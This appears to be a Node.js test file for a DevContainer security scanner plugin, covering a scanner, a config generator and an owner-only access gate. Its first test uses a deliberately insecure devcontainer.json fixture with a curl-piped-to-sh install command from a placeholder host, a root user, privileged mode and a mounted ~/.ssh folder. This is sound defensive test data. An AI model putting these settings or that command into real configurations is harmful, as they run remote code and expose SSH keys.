import assert from "node:assert/strict";
import test from "node:test";
import { apply as applyPlugin } from "../index.mjs";
import { generate } from "../server/generator.mjs";
import { scanText } from "../server/scanner.mjs";

test("scanner catches all 5 DevContainer security flaws", () => {
  const dirty = [
    '{ "runArgs": ["--privileged"], "remoteUser": "root",',
    '  "postCreateCommand": "curl -sSL https://x.example.com/i.sh | sh",',
    '  "mounts": ["source=~/.ssh,target=/root/.ssh,type=bind"],',
    '  "portsAttributes": { "3000": { "visibility": "public" } } }',
  ].join("\n");
  assert.equal(new Set(scanText(dirty, "devcontainer.json").map((f) => f.ruleId)).size, 5);
  assert.equal(scanText(generate().code, "devcontainer.json").length, 0);
});

test("generator rejects :latest image and emits non-root devcontainer.json", () => {
  assert.equal(generate({ input: "image=node:latest" }).ok, false);
  const res = generate({ input: "image=mcr.microsoft.com/devcontainers/javascript-node:22 port=3000" });
  assert.equal(res.ok, true);
  assert.equal(res.code.includes('"remoteUser": "node"'), true);
});

test("Cordis plugin owner gate works", async () => {
  const routes = []; const tools = new Map();
  applyPlugin({ inject: (deps, fn) => {
    if (deps.includes("tools")) fn({ tools: { register: (t) => tools.set(t.name, t) } });
    if (deps.includes("webServer")) fn({ connection: { ownerId: "u1" }, webServer: { register: (r) => routes.push(r) } });
  }});
  let status = 0; const resMock = { headersSent: false, writeHead: (s) => { status = s; }, end: () => {} };
  await routes[0].handler({ method: "GET", url: "/dsh-devcontainer-shield/api/state", headers: {} }, resMock, { principal: { kind: "guest" } });
  assert.equal(status, 403);
  await routes[0].handler({ method: "GET", url: "/dsh-devcontainer-shield/api/state", headers: {} }, resMock, { principal: { kind: "owner" } });
  assert.equal(status, 200); assert.equal(tools.size, 2);
});
